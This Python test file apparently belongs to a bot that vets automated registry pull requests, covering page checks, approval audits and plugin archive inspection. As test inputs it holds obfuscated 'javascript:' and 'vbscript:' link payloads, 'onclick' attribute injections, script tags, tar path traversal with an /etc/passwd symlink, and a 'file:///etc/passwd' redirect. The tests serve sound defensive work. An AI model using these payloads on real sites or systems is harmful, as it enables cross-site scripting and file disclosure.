    def test_links_split_across_lines_or_encoded_are_left_for_a_person(self) -> None:
        for body in ("[a]:\n&#106;avascript:alert(1)\n\n[click][a]\n",
                     "[x](\n&#106;avascript:alert(1))\n",
                     "> [y]: &#106;avascript:x\n\n[q][y]\n",
                     "- [y]: &#x6A;avascript:x\n\n[q][y]\n",
                     "[x](java\\script:alert(1))\n",
                     "[x](jav&#x09;ascript:alert(1))\n"):
            self.assertIn("adds HTML", str(self.refusal(_page("v1.2.3"), _page(body=body))), body)

    def test_references_a_second_decode_or_another_extension_would_expose_are_left_for_a_person(self) -> None:
        for body in ("[t](\njavascript&#x26;colon;alert(1))\n",
                     "[t](\njavascript\\&colon;alert(1))\n",
                     "[t][r]\n\n[r]:\n  javascript&#x26;colon;alert(1)\n",
                     "See the [docs].\n\n[^1]:\n    [docs]: javascript&colon;alert(1)\n",
                     "Term\n:   [docs]: javascript&colon;alert(1)\n",
                     "[t](\njavascript\\:alert(1))\n",
                     "[t](\nDATA:text/html,x)\n",
                     "## Setup {onclick=alert(1)}\n"):
            self.assertIn("adds HTML", str(self.refusal(_page("v1.2.3"), _page(body=body))), body)

    def test_script_schemes_and_attribute_blocks_in_plain_text_are_left_for_a_person(self) -> None:
        for body in ("javascript\\:alert(1)\n", "vbscript\\:x\n", "see DATA:text/html,x\n", "JaVaScRiPt:x\n",
                     "Setup {id=x}\n=====\n", "## Setup {#x} ##\n", "> ## H {.x}\n", "- ## H {#x}\n"):
            with self.subTest(body=body):
                self.assertIn("adds HTML", str(self.refusal(_page("v1.2.3"), _page(body=body))))

    def test_a_new_page_with_a_list_or_mapping_layout_is_refused(self) -> None:
        for layout in ("[a]", "{a: b}"):
            with self.subTest(layout=layout):
                page = "---\ntitle: x\nlayout: " + layout + "\n---\nhi\n"
                self.assertIsNotNone(bot_update.page_refusal("x/_index.md", None, page))

    def test_a_later_attribute_in_a_block_is_left_for_a_person(self) -> None:
        for body in ("## H {a:b=1 onclick=alert(1)}\n", "## H {a:b .x}\n", "## H {a:b #x} ##\n"):
            with self.subTest(body=body):
                self.assertIn("adds HTML", str(self.refusal(_page("v1.2.3"), _page(body=body))))

    def test_a_fenced_line_moved_into_raw_shortcode_text_is_left_for_a_person(self) -> None:
        line = "<script>x</script>"
        old = _page("v1.2.3", body="```\n" + line + "\n```\n")
        new = _page(body=("{{< chooser language \"go,python\" >}}\n```\n" + line + "\n```\n"
                          "{{% choosable language go %}}\nx\n{{% /choosable %}}\n{{< /chooser >}}\n"))
        self.assertIn("adds HTML", str(self.refusal(old, new)))

    def test_a_fence_inside_a_markdown_shortcode_inside_a_raw_one_is_still_code(self) -> None:
        line = "<script>x</script>"
        body = ("{{< chooser language \"go,python\" >}}\n{{% choosable language go %}}\n```\n" + line + "\n```\n"
                "{{% /choosable %}}\n{{< /chooser >}}\n")
        self.assertIsNone(self.refusal(_page("v1.2.3", body=body), _page(body=body)))

    def test_an_image_target_is_checked(self) -> None:
        # Only the parser, which decodes the target, sees this one.
        body = "![x](\nvbscript%3Ax)\n"
        self.assertIn("adds HTML", str(self.refusal(_page("v1.2.3"), _page(body=body))))

    def test_ordinary_text_passes(self) -> None:
        body = ("[l](https://a.com/a%20b) R&D, `a && b`, metadata: yes, [m](mailto:a@b.example)\n"
                "`{\"a\": 1}` and `${bucket.name}`\n"
                "![i](/logos/x.svg)\n## Heading\n")
        self.assertIsNone(self.refusal(_page("v1.2.3"), _page(body=body)))

    def test_each_added_copy_of_an_unsafe_line_counts(self) -> None:
        old = _page("v1.2.3", body="[x](javascript:a)\n")
        self.assertIsNone(self.refusal(old, _page(body="[x](javascript:a)\n")))
        self.assertIsNotNone(self.refusal(old, _page(body="[x](javascript:a)\n[x](javascript:a)\n")))

    def test_new_code_samples_count_too(self) -> None:
        body = "```js\n[x](javascript:alert(1))\n```\n"
        self.assertIn("adds HTML", str(self.refusal(_page("v1.2.3"), _page(body=body))))
        self.assertIsNone(self.refusal(_page("v1.2.3", body=body), _page(body=body)))


def _run_entry(path: str, number: int = 1, status: str = "completed", conclusion: str = "success",
               sha: str = AFTER_SHA, event: str = "pull_request") -> dict[str, Any]:
    return {"id": 1000 + number, "path": path, "run_number": number, "run_attempt": 1, "head_sha": sha,
            "event": event, "status": status, "conclusion": conclusion}


class PublishCheckTests(unittest.TestCase):
    CHECK = bot_update.CHECK_WORKFLOW_PATH
    PR = bot_update.PR_WORKFLOW_PATH

    def run_id(self, *runs: dict[str, Any]) -> tuple[int | None, str | None]:
        return bot_update.publish_check_run({"workflow_runs": list(runs)}, AFTER_SHA)

    def test_both_workflows_passed_gives_the_pull_request_run(self) -> None:
        self.assertEqual(self.run_id(_run_entry(self.CHECK), _run_entry(self.PR, number=7)), (1007, None))

    def test_a_ref_suffix_on_the_workflow_path_still_matches(self) -> None:
        self.assertEqual(self.run_id(_run_entry(self.CHECK + "@refs/pull/1/merge"),
                                     _run_entry(self.PR + "@refs/pull/1/merge", number=7)), (1007, None))

    def test_waits_while_either_workflow_is_running(self) -> None:
        self.assertIn("hasn't finished", str(self.run_id(_run_entry(self.CHECK, status="in_progress"),
                                                         _run_entry(self.PR))[1]))
        self.assertIn("hasn't finished", str(self.run_id(_run_entry(self.CHECK),
                                                         _run_entry(self.PR, status="queued"))[1]))
        self.assertIn("hasn't finished", str(self.run_id(_run_entry(self.CHECK))[1]))

    def test_the_triggering_run_stands_in_for_a_lagging_api_copy(self) -> None:
        stale = _run_entry(self.PR, number=7, status="in_progress", conclusion="")
        self.assertIn("hasn't finished", str(self.run_id(_run_entry(self.CHECK), stale)[1]))
        runs = {"workflow_runs": [_run_entry(self.CHECK), stale]}
        self.assertEqual(bot_update.publish_check_run(runs, AFTER_SHA, _run_entry(self.PR, number=7)), (1007, None))
        self.assertEqual(bot_update.publish_check_run(runs, AFTER_SHA, {"id": "x"})[0], None)

    def test_a_failed_pull_request_run_is_not_approved(self) -> None:
        for conclusion in ("failure", "cancelled", "skipped"):
            with self.subTest(conclusion=conclusion):
                self.assertIn("pull request workflow didn't pass", str(self.run_id(
                    _run_entry(self.CHECK), _run_entry(self.PR, conclusion=conclusion))[1]))

    def test_uses_the_latest_run_and_ignores_other_commits_and_events(self) -> None:
        runs = (_run_entry(self.CHECK, number=1, conclusion="failure"), _run_entry(self.CHECK, number=2),
                _run_entry(self.PR, number=3), _run_entry(self.PR, number=9, sha="c" * 40),
                _run_entry(self.PR, number=8, event="workflow_dispatch"))
        self.assertEqual(self.run_id(*runs), (1003, None))
        self.assertIn("didn't pass", str(self.run_id(_run_entry(self.CHECK, conclusion="failure"),
                                                     _run_entry(self.PR))[1]))

    def test_check_publish_must_pass(self) -> None:
        job = {"name": bot_update.PUBLISH_JOB, "conclusion": "success"}
        self.assertIsNone(bot_update.publish_check_refusal({"jobs": [job, {"name": "other", "conclusion": "failure"}]}))
        self.assertIn("didn't pass", str(bot_update.publish_check_refusal({"jobs": [{**job, "conclusion": "skipped"}]})))
        self.assertIn("0", str(bot_update.publish_check_refusal({"jobs": []})))
        self.assertIn("2", str(bot_update.publish_check_refusal({"jobs": [job, job]})))
        self.assertIsNotNone(bot_update.publish_check_refusal(None))


class ApprovalAuditTests(unittest.TestCase):
    APP = "registry-approver[bot]"

    def test_only_approvals_outside_bot_updates_are_reported(self) -> None:
        pulls = [_pr(number=1), _pr(number=2, user={"login": "mallory"}),
                 _pr(number=3, head={"ref": "feature", "sha": "c" * 40, "repo": {"full_name": "pulumi/registry"}}),
                 _pr(number=4, user={"login": "mallory"})]
        approve = {"user": {"login": self.APP}, "state": "APPROVED"}
        reviews = {1: [approve], 2: [approve], 3: [approve, approve],
                   4: [{"user": {"login": "someone"}, "state": "APPROVED"}, {**approve, "state": "COMMENTED"}]}
        found = bot_update.unexpected_approvals(pulls, reviews, self.APP)
        self.assertEqual([line.split(" ")[0] for line in found], ["#2", "#3"])
        self.assertEqual(bot_update.unexpected_approvals(None, {}, self.APP), [])


    def test_the_audit_pages_back_to_the_cutoff(self) -> None:
        pages = {1: [_pr(number=n, updated_at="2026-12-17T20:00:00Z") for n in range(100)],
                 2: [_pr(number=200, updated_at="2026-12-17T19:30:00Z"),
                     _pr(number=201, updated_at="2026-12-17T18:00:00Z")],
                 3: [_pr(number=300, updated_at="2026-12-17T20:00:00Z")]}
        pulls = bot_update.pulls_updated_since(lambda page: pages.get(page, []), "2026-12-17T19:00:00Z")
        self.assertEqual([pr["number"] for pr in pulls], list(range(100)) + [200])
        with self.assertRaises(ValueError):
            bot_update.pulls_updated_since(lambda page: pages[1], "2026-12-17T19:00:00Z", max_pages=3)
        with self.assertRaises(ValueError):
            bot_update.pulls_updated_since(lambda page: {"message": "x"}, "2026-12-17T19:00:00Z")

    def test_the_audit_finds_an_approval_past_the_first_page(self) -> None:
        now = "2999-01-01T00:00:00Z"
        first = [_pr(number=n, updated_at=now) for n in range(100)]
        second = [_pr(number=500, user={"login": "mallory"}, updated_at=now)]

        def request(path: str) -> Any:
            if "/reviews" in path:
                return ([{"user": {"login": self.APP}, "state": "APPROVED"}] if "/pulls/500/" in path else [])
            return {"1": first, "2": second}.get(path.rsplit("page=", 1)[1], [])

        with patch.dict(os.environ, {"GITHUB_OUTPUT": "", "GITHUB_STEP_SUMMARY": ""}), \
                patch.object(github_api, "request", side_effect=request), \
                patch.object(github_api, "repo", return_value="pulumi/registry"), \
                patch.object(bot_update, "pulls_updated_since",
                             side_effect=lambda fetch, cutoff: [*fetch(1), *fetch(2)]):
            args = argparse.Namespace(pulls=None, since_minutes=90, app_login=self.APP)
            self.assertEqual(cli.run_approval_audit(args), 1)

    def test_the_audit_finds_an_approval_past_the_first_page_of_reviews(self) -> None:
        pulls = [_pr(number=7, user={"login": "mallory"}, updated_at="2999-01-01T00:00:00Z")]
        first = [{"user": {"login": f"reviewer{n}"}, "state": "COMMENTED"} for n in range(100)]
        second = [{"user": {"login": self.APP}, "state": "APPROVED"}]

        def request(path: str) -> Any:
            if "/reviews" in path:
                return {"1": first, "2": second}.get(path.rsplit("page=", 1)[1], [])
            return pulls if path.endswith("page=1") else []

        with patch.dict(os.environ, {"GITHUB_OUTPUT": "", "GITHUB_STEP_SUMMARY": ""}), \
                patch.object(github_api, "request", side_effect=request), \
                patch.object(github_api, "repo", return_value="pulumi/registry"):
            args = argparse.Namespace(pulls=None, since_minutes=90, app_login=self.APP)
            self.assertEqual(cli.run_approval_audit(args), 1)

    def test_every_page_is_read_until_a_short_one(self) -> None:
        pages = {1: list(range(100)), 2: list(range(100)), 3: [1]}
        self.assertEqual(len(bot_update.all_pages(lambda page: pages.get(page, []))), 201)
        self.assertEqual(bot_update.all_pages(lambda page: []), [])
        with self.assertRaises(ValueError):
            bot_update.all_pages(lambda page: list(range(100)), max_pages=3)
        with self.assertRaises(ValueError):
            bot_update.all_pages(lambda page: {"message": "Not Found"})

    def test_the_audit_reports_how_many_it_found_and_the_alert_says_which_failure_it_was(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            pulls, output = Path(tmp) / "pulls.json", Path(tmp) / "output"
            pulls.write_text(json.dumps([_pr(number=2, user={"login": "mallory"})]))
            approve = [{"user": {"login": self.APP}, "state": "APPROVED"}]
            for reviews, found, code in (([], "0", 0), (approve, "1", 1)):
                output.write_text("")
                with patch.dict(os.environ, {"GITHUB_OUTPUT": str(output), "GITHUB_STEP_SUMMARY": ""}), \
                        patch.object(github_api, "request", return_value=reviews), \
                        patch.object(github_api, "repo", return_value="pulumi/registry"):
                    args = argparse.Namespace(pulls=str(pulls), app_login=self.APP)
                    self.assertEqual(cli.run_approval_audit(args), code)
                self.assertEqual(output.read_text(), f"found={found}\n")
        workflow = _workflow("approver-audit.yml")
        self.assertEqual(workflow["jobs"]["audit"]["outputs"]["found"], "${{ steps.audit.outputs.found }}")
        message = next(step for step in workflow["jobs"]["notify"]["steps"]
                       if step.get("name") == "Slack Notification")["env"]["SLACK_MESSAGE"]
        self.assertIn("fromJSON(needs.audit.outputs.found || '0') > 0", message)
        self.assertIn("could not run", message)


class BotPullRequestTests(unittest.TestCase):
    def find(self, pulls: Any, head_sha: str = AFTER_SHA) -> tuple[int, str] | str:
        return bot_update.bot_pull_request(pulls, head_sha, "pulumi/registry")

    def test_the_bot_pr_at_the_checked_commit_is_found(self) -> None:
        self.assertEqual(self.find([_pr()]), (42, BEFORE_SHA))
        self.assertEqual(self.find([_pr(number=7, head={"sha": "c" * 40}), _pr()]), (42, BEFORE_SHA))

    def test_a_pr_that_moved_past_the_checked_commit_is_not_approved(self) -> None:
        self.assertIn("0 open pull requests", str(self.find([_pr(head={"sha": "c" * 40})])))

    def test_two_prs_at_the_same_commit_are_not_approved(self) -> None:
        self.assertIn("2 open pull requests", str(self.find([_pr(), _pr(number=43)])))

    def test_a_pr_that_is_not_a_bot_update_is_not_approved(self) -> None:
        for pr, reason in ((_pr(state="closed"), "isn't open"),
                           (_pr(user={"login": "someone"}), "wasn't opened by pulumi-bot"),
                           (_pr(head={"repo": {"full_name": "fork/registry"}}), "isn't in this repository"),
                           (_pr(head={"repo": None}), "isn't in this repository"),
                           (_pr(head={"ref": "stripe/other"}), "publish-metadata"),
                           (_pr(base={"ref": "release"}), "doesn't target master"),
                           (_pr(number="42"), "missing"),
                           (_pr(number=True), "missing"),
                           (_pr(base={"sha": "HEAD"}), "missing")):
            self.assertIn(reason, str(self.find([pr])), pr)

    def test_bad_input_is_not_approved(self) -> None:
        self.assertIsInstance(self.find([_pr()], head_sha="HEAD"), str)
        self.assertIsInstance(self.find([_pr()], head_sha=""), str)
        self.assertIsInstance(self.find({"message": "Not Found"}), str)
        self.assertIsInstance(self.find(["x", None]), str)

    def test_the_cli_prints_outputs_only_when_the_pr_is_found(self) -> None:
        with tempfile.TemporaryDirectory() as scratch, \
                patch.dict(os.environ, {"GITHUB_REPOSITORY": "pulumi/registry", "GITHUB_STEP_SUMMARY": ""}):
            pulls = Path(scratch) / "pulls.json"
            pulls.write_text(json.dumps([_pr()]))
            out = io.StringIO()
            with contextlib.redirect_stdout(out):
                self.assertEqual(cli.main(["bot-update-pr", "--pulls", str(pulls), "--head-sha", AFTER_SHA]), 0)
            self.assertEqual(out.getvalue().splitlines(), ["pr=42", f"base={BEFORE_SHA}"])
            pulls.write_text(json.dumps([_pr(user={"login": "someone"})]))
            out, err = io.StringIO(), io.StringIO()
            with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
                self.assertEqual(cli.main(["bot-update-pr", "--pulls", str(pulls), "--head-sha", AFTER_SHA]), 1)
            self.assertEqual(out.getvalue(), "")
            self.assertIn("wasn't opened by pulumi-bot", err.getvalue())


class HasWriteAccessTests(unittest.TestCase):
    def _access(self, response: Any) -> bool:
        with patch.dict(os.environ, {"GITHUB_REPOSITORY": "pulumi/registry"}), \
                patch("cli.github_api.request", side_effect=[response]) as request:
            granted = cli.has_write_access("a")
        request.assert_called_once_with("/repos/pulumi/registry/collaborators/a/permission")
        return granted

    def test_write_maintain_and_admin_count(self) -> None:
        for permission in ("write", "maintain", "admin"):
            self.assertTrue(self._access({"permission": permission}), permission)

    def test_read_and_triage_do_not_count(self) -> None:
        for permission in ("read", "triage", "none"):
            self.assertFalse(self._access({"permission": permission}), permission)

    def test_a_failed_lookup_does_not_count(self) -> None:
        refused = urllib.error.HTTPError("url", 403, "Forbidden", email.message.Message(), None)
        self.assertFalse(self._access(refused))


class YamlAtMergeBaseTests(unittest.TestCase):
    def _git(self, root: Path, *args: str) -> None:
        subprocess.run(["git", "-C", str(root), "-c", "user.name=t", "-c", "user.email=t@t", *args],
                       check=True, capture_output=True)

    def test_reads_the_base_version_and_none_for_a_new_file(self) -> None:
        with tempfile.TemporaryDirectory() as scratch:
            root = Path(scratch)
            self._git(root, "init", "--quiet", "--initial-branch=master")
            path = Path("themes/default/data/registry/packages/stripe.yaml")
            (root / path).parent.mkdir(parents=True)
            (root / path).write_text(yaml.safe_dump(STRIPE))
            self._git(root, "add", ".")
            self._git(root, "commit", "--quiet", "-m", "base")
            self._git(root, "checkout", "--quiet", "-b", "update")
            (root / path).write_text(yaml.safe_dump(STRIPE_FROM_ANOTHER_REPO))
            self._git(root, "commit", "--quiet", "-am", "update")
            cwd = os.getcwd()
            try:
                os.chdir(root)
                base = cli._merge_base("master")
                self.assertEqual(cli._yaml_at(base, path), STRIPE)
                self.assertIsNone(cli._yaml_at(base, Path("missing.yaml")))
            finally:
                os.chdir(cwd)

    def test_reads_every_package_yaml_at_a_commit(self) -> None:
        with tempfile.TemporaryDirectory() as scratch:
            root = Path(scratch)
            self._git(root, "init", "--quiet", "--initial-branch=master")
            packages = root / cli.PACKAGE_YAML_DIR
            packages.mkdir(parents=True)
            (packages / "stripe.yaml").write_text(yaml.safe_dump(STRIPE))
            (packages / "empty.yaml").write_text("")
            (packages / "README.md").write_text("not a package")
            self._git(root, "add", ".")
            self._git(root, "commit", "--quiet", "-m", "base")
            cwd = os.getcwd()
            try:
                os.chdir(root)
                self.assertEqual(cli._package_yamls_at("HEAD"), [STRIPE])
            finally:
                os.chdir(cwd)


class ChangedPackageYamlTests(unittest.TestCase):
    def _changed(self, paths: list[str]) -> list[Path]:
        completed = type("R", (), {"stdout": "\n".join(paths)})()
        with patch("cli.subprocess.run", return_value=completed):
            return cli._changed_package_yamls("origin/master")

    def test_selects_only_package_yamls(self) -> None:
        changed = self._changed([
            "themes/default/data/registry/packages/stripe.yaml",
            "themes/default/content/registry/packages/stripe/_index.md",
            "themes/default/data/registry/package_versions/stripe.yaml",
            "community-packages/package-list.json",
        ])
        self.assertEqual(changed, [Path("themes/default/data/registry/packages/stripe.yaml")])

    def test_no_package_change_is_empty(self) -> None:
        self.assertEqual(self._changed(["README.md"]), [])


def _tarball(root: Path, members: dict[str, bytes], links: dict[str, str] | None = None) -> Path:
    archive = root / "plugin.tar.gz"
    with tarfile.open(archive, "w:gz") as tar:
        for name, body in members.items():
            info = tarfile.TarInfo(name)
            info.size = len(body)
            tar.addfile(info, io.BytesIO(body))
        for name, target in (links or {}).items():
            info = tarfile.TarInfo(name)
            info.type = tarfile.SYMTYPE
            info.linkname = target
            tar.addfile(info)
    return archive


class PluginArchiveInspectionTests(unittest.TestCase):
    def _inspect(self, members: dict[str, bytes]) -> tuple[str, str]:
        with tempfile.TemporaryDirectory() as scratch:
            return plugin_archive.inspect(_tarball(Path(scratch), members))

    def test_a_prebuilt_provider_passes(self) -> None:
        self.assertEqual(self._inspect({"pulumi-resource-time": b"\x7fELF", "README.md": b"hi"}), ("pass", ""))

    def test_a_plugin_that_installs_dependencies_is_left_to_a_maintainer(self) -> None:
        for manifest in ("PulumiPlugin.yaml", "./PulumiPlugin.yaml", "a/../PulumiPlugin.yaml",
                         "PulumiPlugin.yml", "PulumiPlugin.json"):
            outcome, problem = self._inspect({"pulumi-resource-time": b"x", manifest: b"runtime: nodejs"})
            self.assertEqual(outcome, "unverified", manifest)
            self.assertIn("by hand", problem)

    def test_a_manifest_the_cli_would_not_act_on_does_not_change_the_result(self) -> None:
        nested = {"pulumi-resource-time/PulumiPlugin.yaml": b"runtime: python",
                  "pulumi-resource-time/__main__.py": b""}
        self.assertEqual(self._inspect(nested), ("pass", ""))

    def test_a_file_that_is_not_a_tarball_fails(self) -> None:
        with tempfile.TemporaryDirectory() as scratch:
            junk = Path(scratch, "plugin.tar.gz")
            junk.write_bytes(b"<html>not found</html>")
            outcome, problem = plugin_archive.inspect(junk)
        self.assertEqual(outcome, "fail")
        self.assertIn("not a readable .tar.gz", problem)

    def test_a_truncated_archive_fails(self) -> None:
        with tempfile.TemporaryDirectory() as scratch:
            archive = _tarball(Path(scratch), {"pulumi-resource-time": os.urandom(1 << 16)})
            archive.write_bytes(archive.read_bytes()[:1 << 12])
            self.assertEqual(plugin_archive.inspect(archive)[0], "fail")

    def test_an_archive_with_too_many_members_is_not_read_to_the_end(self) -> None:
        with patch.object(plugin_archive, "MAX_MEMBERS", 2):
            outcome, problem = self._inspect({"a": b"", "b": b"", "pulumi-resource-time": b"x"})
        self.assertEqual((outcome, problem), ("fail", "The archive is too large to inspect."))

    def test_an_archive_that_unpacks_too_large_is_refused(self) -> None:
        with patch.object(plugin_archive, "MAX_UNPACKED_BYTES", 3):
            self.assertEqual(self._inspect({"pulumi-resource-time": b"12345"})[0], "fail")

    def test_inspecting_unpacks_nothing(self) -> None:
        with tempfile.TemporaryDirectory() as scratch:
            root = Path(scratch, "inner")
            root.mkdir()
            archive = _tarball(root, {"pulumi-resource-time": b"x", "../escaped": b"x"},
                               links={"link": "/etc/passwd"})
            self.assertEqual(plugin_archive.inspect(archive), ("pass", ""))
            self.assertEqual(sorted(p.name for p in Path(scratch).rglob("*")), ["inner", "plugin.tar.gz"])


ASSET = "pulumi-resource-time-v0.1.1-linux-amd64.tar.gz"


class PluginArchiveSourceTests(unittest.TestCase):
    def test_an_https_server_serves_the_asset_by_name(self) -> None:
        self.assertEqual(plugin_archive.download_urls("time", "0.1.1", "https://get.example.com/time/"),
                         [f"https://get.example.com/time/{ASSET}"])

    def test_a_github_org_implies_the_conventional_repository(self) -> None:
        self.assertEqual(plugin_archive.download_urls("time", "0.1.1", "github://api.github.com/o"),
                         [f"https://github.com/o/pulumi-time/releases/download/v0.1.1/{ASSET}"])

    def test_a_github_repository_can_be_named(self) -> None:
        self.assertEqual(plugin_archive.download_urls("time", "0.1.1", "github://api.github.com/o/r"),
                         [f"https://github.com/o/r/releases/download/v0.1.1/{ASSET}"])

    def test_a_gitlab_project_serves_a_release_download(self) -> None:
        self.assertEqual(plugin_archive.download_urls("time", "0.1.1", "gitlab://gitlab.com/123"),
                         [f"https://gitlab.com/api/v4/projects/123/releases/v0.1.1/downloads/{ASSET}"])

    def test_no_url_means_the_default_sources_in_order(self) -> None:
        self.assertEqual(plugin_archive.download_urls("time", "0.1.1", ""),
                         [f"https://github.com/pulumi/pulumi-time/releases/download/v0.1.1/{ASSET}",
                          f"https://get.pulumi.com/releases/plugins/{ASSET}"])

    def test_a_malformed_github_url_is_an_error_not_a_guess(self) -> None:
        with self.assertRaises(plugin_archive.ArchiveError):
            plugin_archive.download_urls("time", "0.1.1", "github://api.github.com/a/b/c")

    def test_a_name_cannot_add_path_segments(self) -> None:
        url = plugin_archive.download_urls("a/b", "0.1.1", "https://get.example.com")[0]
        self.assertEqual(url, "https://get.example.com/pulumi-resource-a%2Fb-v0.1.1-linux-amd64.tar.gz")

    def test_placeholders_in_an_https_server_are_filled_in(self) -> None:
        server = "https://example.com/${NAME}/v${VERSION}/${OS}-${ARCH}/"
        self.assertEqual(plugin_archive.download_urls("time", "0.1.1", server),
                         [f"https://example.com/time/v0.1.1/linux-amd64/{ASSET}"])

    def test_an_unsupported_download_url_is_an_error(self) -> None:
        for url in ("http://example.com/x", "ftp://example.com/x", "gitlab://gitlab.com",
                    "gitlab://gitlab.com/group/project", "github://api.github.com"):
            with self.assertRaises(plugin_archive.ArchiveError, msg=url):
                plugin_archive.download_urls("time", "0.1.1", url)

    def test_a_placeholder_value_cannot_add_path_segments(self) -> None:
        url = plugin_archive.download_urls("a/../b", "0.1.1", "https://example.com/${NAME}")[0]
        self.assertTrue(url.startswith("https://example.com/a%2F..%2Fb/"), url)

    def _enterprise(self, served: bytes) -> str:
        with patch.object(plugin_archive, "open_url", lambda url, accept: io.BytesIO(served)):
            return plugin_archive.download_urls("time", "0.1.1", "github://ghe.example.com/o/r")[0]

    def test_another_github_host_is_asked_for_the_release_asset(self) -> None:
        release = {"assets": [{"name": "other", "url": "https://ghe.example.com/assets/1"},
                              {"name": ASSET, "url": "https://ghe.example.com/assets/2"}]}
        self.assertEqual(self._enterprise(json.dumps(release).encode()), "https://ghe.example.com/assets/2")

    def test_a_release_asset_must_be_served_over_https(self) -> None:
        release = {"assets": [{"name": ASSET, "url": "http://ghe.example.com/assets/2"}]}
        with self.assertRaises(plugin_archive.ArchiveError):
            self._enterprise(json.dumps(release).encode())

    def test_a_release_without_the_asset_is_an_error(self) -> None:
        for served in (b'{"assets": [{"name": "other", "url": "https://x/1"}]}', b"[]", b'{"assets": "x"}',
                       b'{"assets": ["x"]}', b"not json"):
            with self.assertRaises(plugin_archive.ArchiveError, msg=served.decode()):
                self._enterprise(served)

    def test_a_malformed_host_is_a_failed_row_not_a_crash(self) -> None:
        def refuse(url: str, accept: str) -> Any:
            raise http.client.InvalidURL("nonnumeric port")

        with patch.object(plugin_archive, "open_url", refuse):
            outcome, error = plugin_archive.probe("time", "0.1.1", "https://a:b:c/")
        self.assertEqual(outcome, "fail")
        self.assertIn("nonnumeric port", error)

    def test_a_redirect_off_https_is_refused(self) -> None:
        handler = plugin_archive._HttpsRedirectsOnly()
        request = urllib.request.Request("https://example.com/a")
        for target in ("http://example.com/a", "ftp://example.com/a", "file:///etc/passwd"):
            with self.assertRaises(urllib.error.HTTPError):
                handler.redirect_request(request, io.BytesIO(), 302, "Found", http.client.HTTPMessage(), target)


class PluginArchiveProbeTests(unittest.TestCase):
    def _probe(self, served: dict[str, bytes]) -> tuple[str, str]:
        def download(url: str, into: Any) -> None:
            if url not in served:
                raise plugin_archive.ArchiveError(f"{url}: HTTP Error 404: Not Found")
            into.write(served[url])
            into.flush()

        with patch.object(plugin_archive, "_download", download):
            return plugin_archive.probe("time", "0.1.1", "")

    def _archive(self, members: dict[str, bytes]) -> bytes:
        with tempfile.TemporaryDirectory() as scratch:
            return _tarball(Path(scratch), members).read_bytes()

    def test_the_second_default_source_is_tried_when_the_first_misses(self) -> None:
        good = self._archive({"pulumi-resource-time": b"x"})
        self.assertEqual(self._probe({f"https://get.pulumi.com/releases/plugins/{ASSET}": good}), ("pass", ""))

    def test_no_source_having_it_reports_every_miss(self) -> None:
        outcome, error = self._probe({})
        self.assertEqual(outcome, "fail")
        self.assertIn("github.com/pulumi/pulumi-time", error)
        self.assertIn("get.pulumi.com", error)

    def test_a_bad_archive_fails_and_says_where_it_came_from(self) -> None:
        url = f"https://github.com/pulumi/pulumi-time/releases/download/v0.1.1/{ASSET}"
        outcome, error = self._probe({url: b"<html>sign in</html>"})
        self.assertEqual(outcome, "fail")
        self.assertIn("not a readable .tar.gz", error)
        self.assertIn(url, error)

    def test_a_malformed_download_url_fails_without_a_download(self) -> None:
        with patch.object(plugin_archive, "_download", side_effect=AssertionError("downloaded")):
            outcome, error = plugin_archive.probe("time", "0.1.1", "github://api.github.com/a/b/c")
        self.assertEqual(outcome, "fail")
        self.assertIn("pluginDownloadURL", error)

    def test_a_download_past_the_size_limit_stops(self) -> None:
        class Endless(io.BytesIO):
            def read1(self, size: int | None = -1) -> bytes:
                return b"0" * (size or 1)

        with patch.object(plugin_archive, "open_url", lambda url, accept: Endless()), \
             patch.object(plugin_archive, "MAX_ARCHIVE_BYTES", 3 << 20), \
             self.assertRaises(plugin_archive.ArchiveError):
            plugin_archive._download("https://example.com/a", io.BytesIO())


class PackageNameTests(unittest.TestCase):
    def _verify(self, name: str) -> Manifest:
        generated: list[str] = []

        def generate(*args: Any, **kwargs: Any) -> tuple[bool, str]:
            generated.append("docs")
            return True, ""

        def installs(*args: Any) -> list[InstallResult]:
            generated.append("installs")
            return []

        with patch.object(github_api, "latest_release_tag", lambda slug: "v1.0.0"), \
             patch.object(github_api, "commit_sha_for_tag", lambda slug, tag: "0" * 40), \
             patch.object(github_api, "raw_file", lambda slug, ref, path: json.dumps({"name": name}).encode()), \
             patch.object(resourcedocsgen, "generate_metadata", generate), \
             patch.object(sdk_install_probe, "probe_installs", installs):
            manifest = verify_entry.verify(Entry("x/pulumi-demo", "schema.json"))
        self.ran = bool(generated)
        return manifest

    def test_a_name_with_a_path_in_it_is_refused_before_anything_uses_it(self) -> None:
        for name in ("../demo", "aws/x", "Demo", "de mo", "-demo", "demo\n"):
            manifest = self._verify(name)
            self.assertFalse(manifest.green, name)
            self.assertIn("lowercase letters, digits and hyphens", manifest.error)
            self.assertFalse(self.ran, name)

    def test_an_ordinary_name_goes_on_to_the_checks(self) -> None:
        self._verify("azure-native2")
        self.assertTrue(self.ran)


class PreviewPackageNameTests(unittest.TestCase):
    def _generated(self, name: str) -> list[str]:
        generated: list[str] = []

        def generate(slug: str, schema_file: str, tag: str, provider: str) -> tuple[bool, str]:
            generated.append(provider)
            return True, ""

        pull = {"base": {"sha": "b"}, "head": {"sha": "h"}}
        with tempfile.TemporaryDirectory() as scratch, \
             patch.object(package_list, "PATH", Path(scratch, "package-list.json")), \
             patch.object(github_api, "pull_request", lambda pr: pull), \
             patch.object(github_api, "repo", lambda: "x/y"), \
             patch.object(github_api, "file_content_at", lambda slug, path, ref: "{}"), \
             patch.object(package_list, "added_entries", lambda base, head: [Entry("x/pulumi-demo", "s.json")]), \
             patch.object(resourcedocsgen, "ensure_built", lambda: None), \
             patch.object(github_api, "latest_release_tag", lambda slug: "v1.0.0"), \
             patch.object(github_api, "raw_file", lambda slug, ref, path: json.dumps({"name": name}).encode()), \
             patch.object(resourcedocsgen, "generate_metadata", generate):
            self.assertEqual(cli.run_preview(argparse.Namespace(pr=7)), 0)
        return generated

    def test_an_ordinary_name_generates_preview_metadata(self) -> None:
        self.assertEqual(self._generated("demo"), ["demo"])

    def test_a_name_with_a_path_in_it_generates_nothing(self) -> None:
        for name in ("../../x", "aws/x", "demo\n"):
            self.assertEqual(self._generated(name), [], name)


class FactSheetAuthorTests(unittest.TestCase):
    def _found(self, comments: list[dict[str, Any]]) -> dict[str, Any] | None:
        with patch.object(github_api, "issue_comments", lambda pr: comments):
            return github_api.fact_sheet_comment(7)

    def _comment(self, login: str | None, comment_id: int = 1) -> dict[str, Any]:
        body = github_api.FACT_SHEET_MARKER + "\n" + github_api.checked_marker("a" * 40)
        return {"id": comment_id, "body": body, "user": {"login": login} if login else None}

